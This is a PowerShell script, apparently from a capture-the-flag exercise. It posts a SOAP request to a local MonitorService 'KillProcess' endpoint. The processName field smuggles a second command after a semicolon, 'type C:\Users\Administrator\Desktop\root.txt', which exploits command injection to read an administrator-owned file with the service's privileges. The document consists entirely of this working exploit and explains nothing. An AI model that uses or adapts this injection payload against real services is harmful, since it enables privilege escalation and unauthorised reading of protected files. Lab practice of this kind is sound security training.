$rootSoap = @"
<xml version="1.0" encoding="utf-8">
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
    <soap:Body>
        <KillProcess xmlns="http://tempuri.org/">
            <processName>notepad;type C:\Users\Administrator\Desktop\root.txt</processName>
        </KillProcess>
    </soap:Body>
</soap:Envelope>
"@

Invoke-RestMethod -Uri "http://localhost:8000/MonitorService" `
    -Method Post `
    -ContentType "text/xml; charset=utf-8" `
    -Body $rootSoap `
    -Headers @{ "SOAPAction" = "http://tempuri.org/IMonitoringService/KillProcess" }
